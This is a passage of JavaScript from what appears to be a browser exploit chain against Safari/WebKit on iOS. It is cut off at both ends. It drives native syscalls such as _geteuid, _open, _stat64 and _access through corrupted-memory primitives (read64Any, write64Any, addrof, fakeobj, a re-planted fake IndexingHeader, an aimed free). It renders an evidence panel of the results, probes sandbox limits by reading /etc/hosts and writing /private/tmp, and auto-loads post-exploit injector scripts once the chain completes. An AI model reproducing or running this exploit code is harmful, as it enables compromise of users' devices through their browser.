    /* P4 2-hop: site N -> pivot -> invoke -> _getgid (bit1=1 clean return) */
    if (gidQ && want("inv2")) out.inv2 = stage("inv2", true, false,
                               0x271421dc0n, gidQ, [0n, 0n, 0n, 0n]);

    lg("done", { gates: [gIv.ok, gPv.ok, gGid.ok, gPre.ok, gCls.ok, gOp.ok],
                 dir: !!(out.dir && !out.dir.e),
                 dir2: !!(out.dir2 && !out.dir2.e),
                 invlo: !!(out.invlo && !out.invlo.e),
                 inv1: !!(out.inv1 && !out.inv1.e),
                 inv0: !!(out.inv0 && !out.inv0.e),
                 cls: !!(out.cls && !out.cls.e),
                 open: !!(out.op && !out.op.e),
                 pre4: !!(out.pre4 && out.pre4.ok),
                 pre0: !!(out.pre0 && out.pre0.ok),
                 inv2: !!(out.inv2 && !out.inv2.e),
                 dirs: !!(out.dirs && !out.dirs.e),
                 ptab: !!(out.ptab && !out.ptab.e),
                 p20: !!(out.p20 && !out.p20.xe),
                 inv1s: !!(out.inv1s && !out.inv1s.e),
                 accs: !!(out.accs && !out.accs.e),
                 accp: !!(out.accp && !out.accp.e),
                 accv: !!(out.accv && !out.accv.e),
                 inv1v: !!(out.inv1v && !out.inv1v.e),
                 retcap: !!(out.retcap && out.retcap.ok),
                 capgid: !!(out.capgid && out.capgid.ok) });
    return out;
  }

  window.__nc = { run: run, runRow: runRow, mount: mount, rows: ROWS,
                  tag: NTAG, sys: function () { return !!window.sys; },
                  /* nc124: the interactive API's mount, exposed for the
                     Inspector/eval (idempotent; needs __pg.g=1 + NCX) */
                  mountSys: mountSys,
                  /* nc126: the standalone readdir live probe */
                  readdirLive: readdirLive,
                  /* nc127: the statfs/fstatfs/dup/mkpath/notify live probe */
                  sftestLive: sftestLive,
                  /* nc128: RESEARCH.md _umask/mkdir-mode + RESEARCH.md _symlink probe */
                  oe16Live: oe16Live,
                  /* RESEARCH.md §1.2.1: the 24A437 ANECompiler invoke probe */
                  g1testLive: g1testLive };


  /* ===================== the on-device evidence panel ====================
     One static, read-only panel, built in its OWN task after the landing
     (queueUI -> showUI) and attached only under proof (proof() -> attachUI).
     Nothing here runs inside the /pl/arr hook call; no node exists while the
     rows run, so nothing can re-clobber XA-8 before the hook.

     It is a log, not a control surface: plain DOM, INLINE style attributes
     only, no external assets, no buttons, no inputs, no timers, no
     navigation, no new API.  It only reads what this file already keeps (TBL,
     BL/BV, RR/RT, window.__pg, window.__rep) and says so at the bottom: the
     primitives are called by hand from the Safari Web Inspector, on the
     globals the page itself already has.

     Why no <style>: appending one is a Style::Scope::scheduleUpdate source,
     and the old ui() appended it from inside the /pl/arr hook call, i.e.
     before the page's own restore -- exactly the kind of deferred style turn
     that has been killing this chain.  Inline attributes add no stylesheet
     and invalidate no scope. */
  var STY = {
    h1: "font:700 19px/1.35 ui-sans-serif,system-ui;margin:0 0 8px",
    hd: "font:700 16px/1.4 ui-sans-serif,system-ui;margin:20px 0 2px",
    ln: "white-space:pre-wrap;word-break:break-all",
    m: "color:#9fb0c3",
    pass: "color:#3fb950", fail: "color:#ff7b72", warn: "color:#d29922",
    fl: "color:#dbe9ff;background:#12243b;border:1px solid #2f81f7;" +
        "border-radius:8px;padding:10px 12px;margin:22px 0 0;font-size:15px",
    sep: "border-top:1px solid #263140;margin:14px 0"
  };
  var ROOT_STY = "position:fixed;left:0;top:0;right:0;bottom:0;" +
    "z-index:2147483647;background:#0b0f14;color:#e8eef5;overflow:auto;" +
    "-webkit-overflow-scrolling:touch;padding:14px 14px 48px;" +
    "box-sizing:border-box;-webkit-text-size-adjust:100%;" +
    "-webkit-user-select:text;user-select:text;" +
    "font:16px/1.5 ui-monospace,Menlo,monospace";

  /* error codes -> why the row run stopped (the pwn's short tags) */
  var NM = {
    notready: "window.w18ready is false: the page never reached READY",
    noapi: "read64Any / write64Any / addrof are not all functions yet",
    noxa: "window.w18info.base is not a BigInt-able address (no install record)",
    noslot: "read64Any(_stat64 slot) returned null: the slot is unmapped here",
    latehook: ("the hook only saw /pl/restored: the page has already converted "
               + "ARR to ArrayStorage, so nothing is planted"),
    noslide: ("no confirmed S_live: no UText chain (iterator/segments, "
              + "embedded/pointer) and no bounded-scan candidate produced a "
              + "16 KiB-aligned 0 <= prop < 0x20000000 that the table's own "
              + "_stat64 slot answered at slot+prop -- nc/slide names every "
              + "chain it read, so the field that is zero says why"),
    win: ("the fake IndexingHeader at XA-8 could not be re-planted: no rung "
          + "of the verified ladder had a plausible header to stand on, or a "
          + "store did not read back (ARR.length is not 0x20000000), so the "
          + "window is dead"),
    nowin: ("the fake IndexingHeader at XA-8 is not re-plantable, so the rows' "
            + "in-window reads would be dead: nothing was planted"),
    notb: "addrof([])/read64(cell+8) failed, or the butterfly is misaligned",
    gatemagic: ("the UText magic (0x345ad82c) or the pFuncs gate failed: "
                + "nc/slide's ut/ust/ux name the header this run would plant "
                + "into, m/pe say which side of the gate refused"),
    gateeuid: "the _geteuid slot is not the mov x16,#0x19; svc #0x80 stub",
    noncx: "the harness could not mount window.NCX",
    term: ("the planted path qwords did not read back before the trigger: the "
        + "u+0x10 store's IndexingHeader grow wrote over u+8 -- the terminator "
        + "is gone and the path the syscall would see is corrupted "
        + "(RESEARCH.md §4.4.3 Q1; the rows plant x1 first and use a 0x100 "
        + "terminator qword so this must not fire)"),
    throw: "runOnce threw (stack in the payload)"
  };

  /* class tokens -> one inline style attribute.  No <style> element is ever
     created (SubQ advisory #2 item 1); the class name is kept only so the
     offline demo and the test can read the panel's grouping back. */
  function sty(e, cls) {
    var t = String(cls || "").split(" "), out = [], i;
    for (i = 0; i < t.length; i++) if (t[i] && STY[t[i]]) out.push(STY[t[i]]);
    if (out.length) {
      try { e.setAttribute("style", out.join(";")); } catch (x) { }
    }
    return e;
  }
  function el(tag, cls, txt) {
    var e = document.createElement(tag);
    if (cls) e.className = cls;
    if (txt != null) e.textContent = txt;
    return sty(e, cls);
  }
  function line(p, cls, txt) {
    var e = el("div", cls, txt);
    p.appendChild(e);
    return e;
  }
  function hexs(v) {
    try { return "0x" + BigInt(v).toString(16); } catch (e) { return String(v); }
  }
  /* stat st_mode -> "0o100644(reg)": the octal a human compares against a
     shell, plus the Darwin file-type nibble (S_IFMT: 1 fifo, 2 chr, 4 dir,
     6 blk, 8 reg, 10 lnk, 12 sock).  null when the field is absent/not hex. */
  function fmode(s) {
    var h = hxv(s);
    if (!h) return null;
    var v = 0n;
    try { v = BigInt(h.d); } catch (e) { return null; }
    var k = { 1: "fifo", 2: "chr", 4: "dir", 6: "blk", 8: "reg",
              10: "lnk", 12: "sock" }[String(Number((v >> 12n) & 0xfn))];
    return "0o" + v.toString(8) + "(" + (k || "?") + ")";
  }
  /* a field copied into the summary verbatim: only conservative text (the
     ISO-8601 basic stamps the rows already emit) passes -- no conversion, so
     nothing is ever guessed at. */
  function rawv(s) {
    if (s == null) return null;
    s = String(s);
    if (!s || s === "n") return null;
    return /^[0-9A-Za-z.:/_-]+$/.test(s) ? s : null;
  }
  /* "1f5" | "0x1f5" | "-0x2" -> {h:"0x1f5", d:"501"} | null (never a guess) */
  function hxv(s) {
    if (s == null) return null;
    var t = String(s).trim(), neg = false, v;
    if (!t || t === "n") return null;
    if (t.charAt(0) === "-") { neg = true; t = t.slice(1); }
    if (/^0x/i.test(t)) t = t.slice(2);
    if (!/^[0-9a-f]+$/i.test(t)) return null;
    t = t.replace(/^0+/, "") || "0";
    try { v = BigInt("0x" + t); } catch (e) { return null; }
    if (neg) v = -v;
    return { h: "0x" + (neg ? "-" : "") + t, d: String(v) };
  }
  /* One verdict field as *plain decimal* (null when the row left it empty or
     it is not numeric).  The field's type in the row metadata decides the
     reading: "h"
     is a hex bit pattern (0x1f5 -> "501"), "d" is already decimal.  Only those
     two types are ever converted -- hxv() reads bare digits as hex, so a
     field of any other type is reported as absent rather than guessed at.
     This is the single definition behind both the nc/sum beacon and the
     panel's `dec` line, so a log reader and the phone cannot disagree. */
  function fdtype(m, name) {
    var k;
    for (k = 0; k < m.fields.length; k++) {
      if (m.fields[k][0] === name) return m.fields[k][1];
    }
    return null;
  }
  function decof(m, map, name) {
    var ty = fdtype(m, name), raw = map ? map[name] : null;
    if (raw == null || raw === "" || raw === "n") return null;
    if (ty !== "h" && ty !== "d") return null;
    if (ty === "d") return /^[0-9]+$/.test(String(raw)) ? String(raw) : null;
    var h = hxv(raw);
    return h ? h.d : null;
  }
  /* The decimal pairs of one row, from the row metadata's own `dec` spec,
     whose entries are [field, label] or [field, label, group].  Two in the
     same group read the SAME native return at two widths (euid's `ofq`/`of`:
     the qword and its low 32 bits), so the second is reported only when it
     DISAGREES with the first -- duplication is noise, disagreement is
     evidence.  One definition, used by nc/sum and by the panel.

     Each entry is [label, decimal, hexOrNull]: the hex form is carried for an
     "h" field only, so the panel can print the canonical `0x1f5 = 501` while
     nc/sum (which only ever uses [0] and [1]) stays plain decimal.

     A 4th element selects a NON-decimal reading of the raw field text, for
     the stat rows' human formats (RESEARCH.md §4.4.3 Q4 reporting): "oct" renders
     an "h" mode as `0o100644(reg)` and "raw" copies conservative text (the
     ISO-8601 basic stamps) verbatim.  Both are opt-in per entry; the default
     stays the decimal-only conversion above. */
  function declist(m, map) {
    var out = [], sp = m.dec || [], k, dv, g, hh, raw, seen = {}, xf;
    for (k = 0; k < sp.length; k++) {
      raw = map ? map[sp[k][0]] : null;
      xf = (sp[k].length > 3) ? sp[k][3] : null;
      if (xf === "oct") {
        dv = fmode(raw);
        if (dv == null) continue;
        out.push([sp[k][1], dv, null]);
        continue;
      }
      if (xf === "raw") {
        dv = rawv(raw);
        if (dv == null) continue;
        out.push([sp[k][1], dv, null]);
        continue;
      }
      dv = decof(m, map, sp[k][0]);
      if (dv == null) continue;
      g = (sp[k].length > 2) ? sp[k][2] : null;
      if (g != null) {
        if (seen[g] === dv) continue;
        seen[g] = dv;
      }
      hh = null;
      if (fdtype(m, sp[k][0]) === "h") {
        raw = map ? map[sp[k][0]] : null;
        hh = hxv(raw) ? hxv(raw).h : null;
      }
      out.push([sp[k][1], dv, hh]);
    }
    return out;
  }
  function parse(raw) {
    if (typeof raw !== "string") return null;
    var s = raw.replace(/^\s+/, "");
    if (s.charAt(0) !== "{") return null;
    try { return JSON.parse(s); } catch (e) { return null; }
  }

  /* One row result -> {meta, obj, raw, map, list}.  The field names/types come
     from the generated row metadata, next to the row itself, so a label cannot
     drift silently: if the count ever disagrees the panel prints f0..fN
     instead of a wrong name. */
  function decode(i, raw) {
    var m = META.rows[i], o = parse(raw), s = null, k, a, list = [], map = {};
    if (o && typeof o.v === "string") s = o.v;
    else if (typeof raw === "string" && raw.slice(0, 2) !== "x:" &&
             raw.charAt(0) !== "{" && raw !== "null") s = raw;
    if (s != null) {
      a = s.split(":");
      var named = (m.fields.length === a.length);
      for (k = 0; k < a.length; k++) {
        var n = named ? m.fields[k][0] : ("f" + k);
        map[n] = a[k];
        list.push([n, named ? m.fields[k][1] : "a", a[k]]);
      }
    }
    return { meta: m, obj: o, raw: raw, map: map, list: list, s: s };
  }

  function flag(n, v) {
    if (n.slice(0, 3) === "st2" || n === "gate") {
      if (v === "2") return "2 (matches the table target)";
      if (v === "1") return "1 (MISMATCH: wrong build or slide)";
      if (v === "z") return "z (slot reads 0)";
      if (v === "0") return "0 (slot unreadable)";
    }
    if (n === "ck") {
      if (v === "2") return "2 (static candidate matched)";
      if (v === "1") return "1 (embedded candidate matched)";
      if (v === "0") return "0 (REFUSED: no UText magic)";
    }
    if (n === "chg") {
      if (v === "1") return "1 (the kernel wrote the struct: path exists)";
      if (v === "0") return "0 (sentinel intact: path absent)";
    }
    if (n === "p1" || n === "p2") {
      if (v === "1") return "1 (pFuncs matches)";
      if (v === "0") return "0 (pFuncs DIFFERS)";
    }
    return v;
  }
  function render(kind, n, v) {
    if (v == null || v === "") return "\u2014";
    var s = String(v), h;
    if (kind === "x") return s ? "exception: " + s : "\u2014";
    if (s === "n" && kind !== "f" && kind !== "x") return "\u2014 (absent)";
    if (kind === "f") return flag(n, s);
    if (kind === "d") {
      if (/^-?\d+$/.test(s)) {
        try { return s + " = " + hexs(BigInt(s)); } catch (e) { return s; }
      }
      return s;
    }
    if (kind === "h") { h = hxv(s); return h ? h.h + " = " + h.d : s; }
    return s;
  }

  /* the row-specific reading: what the numbers mean */
  function meaning(d) {
    var m = d.map, t = d.meta.tag;
    if (t === "euid" || t.indexOf("id_") === 0) {
      /* `of` (ret32) is the sink's w0 -- the verdict the TG11 recipe
         guarantees.  ofq's HIGH half is chunkLength (0x258 on the real
         chunk), never return data, so comparing ofq's decimal against 501
         read 2576980378101 and always said "501 was expected"
         (RESEARCH.md). */
      var q = hxv(m.of);
      var who = { euid: "_geteuid()", id_e2: "_geteuid() [2nd cell]",
                  id_u: "_getuid()", id_g: "_getgid()",
                  id_eg: "_getegid()" }[t] || "get*()";
      if (q) {
        return who + " -> " + q.h + " = " + q.d +
               (q.d === "501" ? " (uid 501 = mobile: the return channel is live)"
                               : (q.d === "0" ? " (0: a ROOT renderer -- a real finding, not a row failure)"
                                              : " (501 was expected)")) +
                " \u00b7 ut+0x28 sink, ck=" + m.ck;
      }
      return who + ": no sink readback (ut+0x28 = " + (m.of || "n") + ")";
    }
    if (t.indexOf("ac_") === 0) {
      if (t.indexOf("acw_") === 0) {
        /* the pivot _open capability rows: the FD is the answer -- the
           containing-shape ac rows' every sink store was washed by
           ucstrTextAccess's 0-store (RESEARCH.md), so a mode probe
           through that sink was vacuous.  {e:'nofd'} = the open DENIED (a
           successful probe, not a row failure). */
        if (d.obj && d.obj.e === "nofd") {
          return "open(" + (d.meta.path || "?") + ", " + (m.flags || "?") +
                 ") -> DENIED (no descriptor: the sandbox" +
                 (t === "acw_tw" ? " has no /private/tmp write rule -- THE " +
                  "Air discriminator" : " or the mode denies it") +
                 "), a successful probe";
        }
        var nmo = hxv(m.nm);
        return "open(" + (d.meta.path || "?") + ", " + (m.flags || "?") +
               ") -> ALLOWED: descriptor " + (nmo ? nmo.d : "?") +
               " named by the scan (" + (t === "acw_tw"
                                         ? "created in /private/tmp -- NO " +
                          "sandbox enforcement on Air would be a finding"
                                         : "ino " + (m.ino || "?")) + ")";
      }
      /* the clone-first rows: of IS the callee's w0 -- first() has no tail
         (the containing shape's every store was washed by
         ucstrTextAccess's 0-store, RESEARCH.md) */
      var qa = hxv(m.of);
      var acc = "_access('" + (d.meta.path || "/etc/hosts") + "', F_OK)";
      var ck2 = hxv(m.ck2);
      if (m.ck2 === "0") {
        return acc + ": the clone UText was NOT found (ck2=0) -- of is " +
               "meaningless this pass (of0=" + m.of0 + ")";
      }
      if (qa) {
        var den = qa.d === "4294967295";
        return acc + " -> " + qa.h + " = " + qa.d +
               (den ? " (DENIED -- ENOENT on the absent path: the site-A " +
                      "sink carries REAL _access returns, PROOF the " +
                      "channel works)"
                    : qa.d === "0" ? " (ALLOWED" +
                     (t === "ac_cf" ? ")" : " -- THE CHANNEL IS BROKEN: a " +
                      "guaranteed-denied probe answered 0; trust only the " +
                      "acw_* open probes)")
                   : " (neither 0 nor -1 -- WASH)") +
               " \u00b7 first() sink (clone " + (ck2 ? ck2.d : "?") +
               "), of0=" + m.of0;
      }
      return acc + ": no sink readback (ut+0x28 = " + (m.of || "n") + ")";
    }
    if (t === "rc4_ls0" || t === "rc4_ls1") {
      var sp = d.meta.path || META.path;
      if (m.chg === "1") {
        var fm = fmode(m.mode), dsz = null;
        /* size is a "d" field: already decimal on the wire */
        if (m.size != null && /^\d+$/.test(String(m.size))) dsz = String(m.size);
        return '_stat64("' + sp + '") filled the struct: the file exists' +
               (fm ? ", mode " + fm : "") +
               (dsz ? ", size " + dsz + " B" : "") +
               (m.biso && m.biso !== "n" ? ", birthtime " + m.biso : "") +
               (m.miso && m.miso !== "n" ? ", mtime " + m.miso : "");
      }
      if (m.chg === "0") {
        return '_stat64("' + sp + '") left the 0x5A sentinel: the stat did ' +
               'not land (the file exists, so this is a call-shape failure, ' +
               'not a file-absent reading)';
      }
      return "no change flag";
    }
    if (t === "rc4_op") {
      var co = hxv(m.cnt);
      return '_open("' + (d.meta.path || META.path) + '") cnt ' +
             (co ? co.h + " = " + co.d : String(m.cnt)) +
             " (chunkOffset: the walk counter at ut+0x28 -- site N discards " +
             "the callee return, so this is NOT an fd)" +
             '; path read back as "' + (m.path || "") + '"';
    }
    if (t === "ur1" || t === "ur2") {
      if (t === "ur1") {
        var ufs = hxv(m.fs);
        return "'/dev/urandom' stat + open(O_RDONLY|O_CLOEXEC), every burst " +
               "fd named by the scan" +
               (ufs && ufs.d !== "0" ? ": first descriptor " + ufs.d +
                " (rdev " + (m.rdev || "n") + ")" : ": no descriptor matched") +
               " -- the getentropy capability without the blocked slot";
      }
      return "'/dev/urandom' bytes " + (m.b || "n") +
             " (hex pairs; constant across runs would DISPROVE randomness)" +
             "; " + (m.nc ? hxv(m.nc).d : "?") + " matched fd(s) closed";
    }
    if (t === "hs1" || t === "hs2") {
      if (t === "hs1") {
        var hfs = hxv(m.fs);
        return "'/etc/hosts' stat + open(O_RDONLY|O_CLOEXEC), every burst " +
               "fd named by the scan" +
               (hfs && hfs.d !== "0" ? ": first descriptor " + hfs.d +
                " (burst K=" + (m.K || "?") + ")" : ": no descriptor matched") +
               " \u00b7 read-only";
      }
      return "'/etc/hosts' content " + (m.b0 || "n") +
             " (hex pairs, sample order; dst i holds file[cum(K)-1], " +
             "K=" + (m.K || "n") + " -- the bytes differing across bursts " +
             "is the offset-advanced proof); " +
             (m.nc ? hxv(m.nc).d : "?") + " matched fd(s) closed";
    }
    if (t === "cw") {
      var cwd = m.cwd || "(empty)";
      return "_getcwd() -> \"" + cwd + "\"" +
             (cwd === "/" ? " (cwd is /: the container tmp is NOT discovered" +
                            " -- the S4b fallbacks are blocked, see the row's" +
                            " call text)"
                          : (cwd.indexOf("/tmp") >= 0
                             ? " (ends in tmp: this IS the writable directory)"
                             : "")) +
             " \u00b7 the return is discarded; the path is read from the buffer";
    }
    if (t === "st") {
      var out = [];
      out.push(m.st2_stat64 === "2" ? "_stat64 slot matches " +
               hexs(TBL.stat64.target) : "_stat64 slot does NOT match " +
               hexs(TBL.stat64.target));
      out.push(m.st2_geteuid === "2" ? "_geteuid slot matches " +
               hexs(TBL.geteuid.target) : "_geteuid slot does NOT match " +
               hexs(TBL.geteuid.target));
      var a = hxv(m.qword_stat64), b = hxv(m.qword_geteuid);
      if (a) out.push("_stat64 qword " + a.h + " = " + a.d);
      if (b) out.push("_geteuid qword " + b.h + " = " + b.d);
      return out.join(" \u00b7 ");
    }
    return d.s == null ? "\u2014" : "returned " + d.s;
  }

  function judge(d) {
    var k, v;
    if (d.raw == null) return ["\u2014", "not run: the glue stopped before this row", "warn"];
    if (d.obj && d.obj.e) {
      /* the capability rows' DENIED probe is the expected Air verdict, not
         a row failure: {e:'nofd'} = the bounded scan found no descriptor,
         i.e. the open was refused -- a successful probe of the denial
         (RESEARCH.md).  Any other early abort stays FAIL. */
      if (d.obj.e === "nofd" && d.meta.tag.indexOf("acw_") === 0) {
        return ["PASS*", "open(" + (d.meta.path || "?") + ") DENIED -- the " +
                "sandbox/mode refused the open; the probe worked", "warn"];
      }
      return ["FAIL", "gate " + d.obj.e + ": " + (NM[d.obj.e] || "row aborted"), "fail"];
    }
    if (typeof d.raw === "string" && d.raw.slice(0, 2) === "x:") {
      return ["FAIL", "threw: " + d.raw.slice(2), "fail"];
    }
    for (k in d.map) {
      if (!d.map.hasOwnProperty(k)) continue;
      v = String(d.map[k]);
      if (k === "ck") {
        if (v === "0") return ["FAIL", "the plant gate refused (ck=0)", "fail"];
      } else if (k.slice(0, 3) === "st2" || k === "gate") {
        if (v === "1") return ["FAIL", "slot mismatch (" + k + " = 1)", "fail"];
        if (v === "0" || v === "z") {
          return ["FAIL", "slot unreadable (" + k + " = " + v + ")", "fail"];
        }
      }
    }
    if (d.map.xe) return ["PASS*", meaning(d) + " \u00b7 the trigger threw", "warn"];
    return ["PASS", meaning(d), "pass"];
  }

  /* ---- the panel: build detached, attach under proof ---------------------
     queueUI() is the only thing the row run and the beacon hook call: it arms
     ONE zero-delay task.  showUI() (that task) builds the panel and, if the
     proof gate passes, attaches it.  Nothing is appended while the landing
     task is still on the stack, so the panel can neither perturb the row run
     at /pl/arr nor the page's restore.  Not exposed: no show() API, no
     global (SubQ advisory #2 items 2 and 3). */
  function note(s) {
    try {
      if (window.console && window.console.log) {
        window.console.log("nc/ui " + s);
      }
    } catch (e) {}
  }
  /* Attach is gated on proof that the page survived the landing.  Two
     independent proofs, either one is enough:
       * window.__rep (the page's own repair probe, nc42): `p` is the number of
         documents it patched; it is set after the rep2d flush (and the iso
         path's y1 marker follows it), so p >= 1 means the page's side of the
         repair is in place;
       * window.__pg.g (this file's gate): set only after the XA-8 header was
         re-planted AND VERIFIED, the slide confirmed on the table's own
         _stat64 slot, the UText magic matched and the _geteuid stub read back.
     A __rep that exists with p = 0 (the repair found nothing) refuses: the
     attach forces style/layout, and that is exactly the case the advisory
     says not to trust.  Fail closed. */
  function proof() {
    var r = window.__rep, pg = window.__pg, p, g;
    p = (r && typeof r.p === "number") ? r.p : -1;
    g = (pg && pg.g === 1) ? 1 : 0;
    if (p >= 1) return { ok: 1, why: "__rep.p=" + p };
    if (p === 0) return { ok: 0, why: "__rep.p=0: the page's repair found nothing" };
    if (g) return { ok: 1, why: "__pg.g=1 (verified gate; no __rep on this path)" };
    return { ok: 0, why: "no repair proof (__rep and __pg both absent)" };
  }
  function queueUI() {
    if (uiQ || !SHOW) return;
    uiQ = 1;
    try { setTimeout(showUI, 0); } catch (e) { note("no timer: " + e); }
  }
  function showUI() {
    var pf = proof(), root = null;
    try { root = buildUI(BOOM); } catch (e) {
      note("build threw: " + String(e && e.message || e));
      return;
    }
    if (!root) { note("no document to build into"); return; }
    if (!pf.ok) { note("built, kept hidden: " + pf.why); return; }
    try { attachUI(root); } catch (e) {
      note("attach threw: " + String(e && e.message || e));
      return;
    }
    note("shown: " + pf.why);
  }
  /* Showing the panel is a style/layout pass, and the page's DOM is the object
     the chain damaged.  So the panel REPLACES the body's children: the run DOM
     is detached first, and only then is the <html> display:none that
     isoQuiesce() leaves behind (page:244) lifted.  The forced restyle then
     walks html -> body -> panel -- the fresh-document case -- instead of the
     damaged page tree (SubQ advisory #2 item 3). */
  function attachUI(root) {
    var d = document, b = d.body, de = d.documentElement, i, kids;
    if (b && typeof b.replaceChildren === "function") {
      b.replaceChildren(root);
    } else if (b) {
      kids = [];
      for (i = 0; i < b.childNodes.length; i++) kids.push(b.childNodes[i]);
      for (i = 0; i < kids.length; i++) b.removeChild(kids[i]);
      b.appendChild(root);
    }
    if (de && de.style && de.style.display === "none") de.style.display = "block";
    return root;
  }

  /* ---- auto-Halfboard at chain completion (DEFAULT ON: ?halfauto=0 off) --
     QEND() (the terminal /budget boundary) queues window.__ncFbBoot, which
     mounts the post-exploit Load Browser button.  Unless the page URL
     carries `halfauto=0`, arm() wraps that function: the wrapper runs the
     page's own loader first and only then fetches the Halfboard injector.
     No timer, DOM node or fetch is added while the chain runs; a roll that
     never reaches QEND never loads Halfboard.  If QEND runs more than once
     the `halfLoaded` guard keeps a single overlay (the injector is itself
     idempotent and honours the user's close).  Defined here, in the panel
     section, so the glue's pre-panel document.* rule
     (native-call/test_ui.py) still holds. */
  var halfLoaded = 0;
  function ncHalfboard() {
    if (halfLoaded) return;
    halfLoaded = 1;
    try {
      var s = document.createElement("script");
      s.src = "/tools/halfboard_inject.js?v=" + Date.now();
      s.async = true;
      (document.head || document.documentElement).appendChild(s);
    } catch (e) {}
  }
  var sysExtrasLoaded = 0;
  function ncSysExtras() {
    if (sysExtrasLoaded) return;
    sysExtrasLoaded = 1;
    try {
      var sy = window.sys || window.NCSYS || null;
      if (!sy || (typeof sy !== "object" && typeof sy !== "function")) {
        window.__ncSysExtrasAuto = {state: "no-sys", b2: false, coreipc: false};
        return;
      }
      if (sy.b2 && sy.coreipc) {
        window.__ncSysExtrasAuto = {state: "loaded", b2: true, coreipc: true};
        return;
      }
      window.__ncSysExtrasLoading = 1;
      var se = document.createElement("script");
      se.src = "/native-call/sys_extras.js?v=" + Date.now();
      se.async = true;
      se.onload = function () {
        window.__ncSysExtrasLoading = 0;
        var s2 = window.sys || window.NCSYS || null;
        window.__ncSysExtrasAuto = {state: "loaded",
          b2: !!(s2 && s2.b2), coreipc: !!(s2 && s2.coreipc)};
      };
      se.onerror = function () {
        window.__ncSysExtrasLoading = 0;
        window.__ncSysExtrasAuto = {state: "error", b2: false, coreipc: false};
      };
      (document.head || document.documentElement).appendChild(se);
    } catch (e) {
      window.__ncSysExtrasLoading = 0;
      window.__ncSysExtrasAuto = {state: "error", b2: false, coreipc: false};
    }
  }

  function buildUI(boom) {
    if (UI) return UI.root;
    var d = document, root;
    if (!d || typeof d.createElement !== "function") return null;

    root = el("div");
    root.id = "w18ui";
    try { root.setAttribute("style", ROOT_STY); } catch (x) {}
    UI = { root: root };

    var i, j, done = 0, lastTag = "", lastText = "", nok = 0, nbad = 0;
    var sent = [];
    for (i = 0; i < BN; i++) {
      if (BL[i] === "done") done = 1;
      lastTag = BL[i];
      lastText = BV[i];
      sent.push(NTAG + "/" + BL[i]);
    }
    for (i = 0; i < ROWS.length; i++) {
      j = judge(decode(i, RR[i]));
      if (j[2] === "pass" || j[2] === "warn") nok++;   /* warn = the expected
                                     denial/throw readings, not failures */
      if (j[2] === "fail") nbad++;
    }

    line(root, "h1", "w18 native-call evidence");

    /* -- status: did the chain complete, and did the rows run? ------------ */
    var word = "STOPPED", cls = "fail", tl;
    if (boom) {
      word = "ERROR";
      tl = "runOnce threw: " + String(boom && boom.message || boom);
    } else if (done) {
      word = nbad ? "PARTIAL" : "CHAIN COMPLETED";
      cls = nbad ? "warn" : "pass";   /* warn rows (the expected denials)
                                         do not block COMPLETED */
      tl = nok + " of " + ROWS.length + " rows returned a verdict" +
           (nbad ? ", " + nbad + " failed" : "") + " \u00b7 nc/done was sent";
    } else {
      tl = "the row run stopped at " + NTAG + "/" + lastTag + ": " +
           (NM[lastTag] || "early return") +
           (lastText ? " (" + lastText + ")" : "");
    }
    line(root, "hd " + cls, word);
    line(root, "ln " + cls, tl);

    line(root, "sep", "");
    line(root, "ln m", "rows " + ROWS.length + " \u00b7 run " +
      (t1 ? Math.round(t1 - t0) + " ms" : "not run") + " \u00b7 table " + TBL.key +
      (TBL.build ? " \u00b7 build " + TBL.build : "") +
      (TBL.model ? " \u00b7 model " + TBL.model : ""));
    line(root, "ln m", "landing w18ready=" + (!!window.w18ready) +
      " w18status=" + String(window.w18status) +
      " \u00b7 read64Any=" + typeof window.read64Any +
      " write64Any=" + typeof window.write64Any +
      " read64=" + typeof window.read64 +
      " addrof=" + typeof window.addrof +
      " fakeobj=" + typeof window.fakeobj);
    line(root, "ln m", window.__pg
      ? "gate S=" + hexs(window.__pg.S) + " = " + String(window.__pg.S) +
        " (" + (window.__pg.Ssrc || "?") +
        ") Tb=" + hexs(window.__pg.Tb) +
        " ut=" + hexs(window.__pg.ut) + " pf=" + hexs(window.__pg.pf)
      : "gate absent: window.__pg was never armed");
    line(root, "ln m", "slots _stat64 " + hexs(TBL.stat64.slot) + " -> " +
      hexs(TBL.stat64.target) + " \u00b7 _geteuid " + hexs(TBL.geteuid.slot) +
      " -> " + hexs(TBL.geteuid.target));
    line(root, "ln m", "beacons " + (sent.length ? sent.join(" -> ") : "none"));
    /* the summary line the wire got, verbatim: the same decimals, so the phone
       and the classifier cannot disagree about what the rows returned */
    for (i = 0; i < BN; i++) {
      if (BL[i] === "sum") {
        line(root, "ln", "sum   " + BV[i]);
        break;
      }
    }

    /* -- A2 (RESEARCH.md §1.7.1): the quiet window -------------
       The screen was blank from the ?iso=1 quiesce (just before the aimed
       free) until this panel attached: that is by design, and the /q1//q2
       reports QSEEN stashed at hook time are the timeline of what ran inside
       it.  Read-only like the rest of the panel: no interaction, no timer,
       and nothing here ran inside the window itself. */
    line(root, "sep", "");
    line(root, "hd", "quiet window \u00b7 parent DOM hidden from " +
      "/cont/quiesce_pre to this panel");
    if (QSEEN.length) {
      for (i = 0; i < QSEEN.length; i++) {
        line(root, "ln m", "  " + QSEEN[i]);
      }
    } else {
      line(root, "ln m", "  (no /q1 or /q2 report reached the glue: quiet " +
        "mode off, or ?nc=1 absent)");
    }
    line(root, "ln", "why blank: ?iso=1 hides <html> right before the aimed " +
      "free, so no style/layout pass can reach the dangling Style::Scope " +
      "resolver -- this panel is the first thing painted since " +
      "(RESEARCH.md §1.7.1)");

    /* -- one block per native-call row ----------------------------------- */
    for (i = 0; i < ROWS.length; i++) {
      (function (i) {
        var d2 = decode(i, RR[i]), jd = judge(d2), m = d2.meta, q;
        line(root, "sep", "");
        line(root, "hd", (i + 1) + ". " + m.name);
        line(root, "ln " + jd[2], "   " + jd[0] + " \u00b7 " +
          (RT[i] != null ? RT[i] + " ms" : "not run") + " \u00b7 " +
          NTAG + "/" + m.tag);
        line(root, "ln m", "   call  " + m.call);
        if (d2.s != null) {
          line(root, "ln", "   ret   " + d2.s);
        } else if (d2.obj && d2.obj.e) {
          line(root, "ln fail", '   ret   {"e":"' + d2.obj.e + '"}');
        }
        /* the return values again, decimal first: the hex in `ret` is the
           wire format, this is the number a human compares against a log.
           An "h" field gets its canonical pair (`0x1f5 = 501`), a "d" field
           is already decimal (`1700000000`).  Same spec, same de-duplication
           as nc/sum, so the panel and the beacon cannot drift. */
        var dsp = declist(m, d2.map), qi, dtxt;
        for (qi = 0; qi < dsp.length; qi++) {
          dtxt = dsp[qi][2] ? (dsp[qi][2] + " = " + dsp[qi][1]) : dsp[qi][1];
